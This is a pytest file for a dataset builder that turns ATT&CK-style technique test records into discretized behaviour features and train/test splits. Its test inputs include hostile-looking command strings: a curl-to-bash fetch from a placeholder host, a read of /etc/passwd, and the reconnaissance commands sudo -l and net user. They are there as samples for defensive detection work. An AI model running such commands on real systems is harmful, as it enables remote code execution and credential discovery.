"""Tests for Task 1.4 — behaviour dataset construction."""

from __future__ import annotations

import csv
import sys
from collections import Counter, defaultdict
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from gnsr.common.paths import PROCESSED_DIR  # noqa: E402
from gnsr.dataset.behavior_dataset import (  # noqa: E402
    CSV_COLUMNS,
    assign_split,
    build_rows,
    discretize,
    primary_binary,
)

CSV_PATH = PROCESSED_DIR / "behavior_dataset.csv"


# --- pure discretizer tests (no data needed) --------------------------------
@pytest.mark.parametrize(
    "command,expected",
    [
        ("whoami", "whoami"),
        ("/usr/bin/cat /etc/passwd", "cat"),
        ('C:\\Windows\\System32\\cmd.exe /c whoami', "cmd.exe"),
        ("sudo -l", "sudo"),
        ("call foo.bat", "foo.bat"),
        ("# a comment\nnet user", "net"),
        ("", ""),
    ],
)
def test_primary_binary(command: str, expected: str) -> None:
    assert primary_binary(command) == expected


def test_discretize_flags() -> None:
    rec = {
        "technique_id": "T1105", "technique_name": "Ingress Tool Transfer",
        "test_guid": "g1", "test_name": "t", "executor": "bash",
        "platforms": ["linux"], "elevation_required": False,
        "command": "curl http://x/y | bash > /tmp/out",
    }
    row = discretize(rec)
    assert row["has_network"] is True
    assert row["has_pipe_or_redirect"] is True
    assert row["has_path"] is True
    assert row["platform"] == "linux"
    assert row["sub_technique"] is False
    assert row["command_length_bucket"] == "short"


def test_discretize_multi_platform() -> None:
    row = discretize({"technique_id": "T1", "platforms": ["windows", "linux"], "command": "x"})
    assert row["platform"] == "multi"


def test_assign_split_is_deterministic_and_stratified() -> None:
    records = [
        {"technique_id": "T1", "test_guid": f"a{i}", "test_name": f"n{i}", "command": "x"}
        for i in range(10)
    ] + [{"technique_id": "T2", "test_guid": "b0", "test_name": "n", "command": "x"}]
    rows1 = assign_split(build_rows(records))
    rows2 = assign_split(build_rows(records))
    assert [r["split"] for r in rows1] == [r["split"] for r in rows2]  # deterministic
    by_tech = defaultdict(set)
    for r in rows1:
        by_tech[r["technique_id"]].add(r["split"])
    assert by_tech["T1"] == {"train", "test"}   # multi-test -> both sides
    assert by_tech["T2"] == {"train"}           # single test -> train


# --- dataset artifact tests (skip if not built) -----------------------------
@pytest.fixture(scope="module")
def rows() -> list[dict]:
    if not CSV_PATH.exists():
        pytest.skip("behavior_dataset.csv not built; run scripts/07_build_behavior_dataset.py")
    with CSV_PATH.open(encoding="utf-8", newline="") as fh:
        return list(csv.DictReader(fh))


def test_csv_has_expected_columns(rows) -> None:
    assert list(rows[0].keys()) == CSV_COLUMNS


def test_no_split_leakage(rows) -> None:
    guids = [r["test_guid"] for r in rows if r["test_guid"]]
    assert len(guids) == len(set(guids))


def test_every_row_has_a_technique_label(rows) -> None:
    assert all(r["technique_id"].startswith("T") for r in rows)


def test_class_distribution_has_no_empty_technique(rows) -> None:
    counts = Counter(r["technique_id"] for r in rows)
    assert min(counts.values()) >= 1
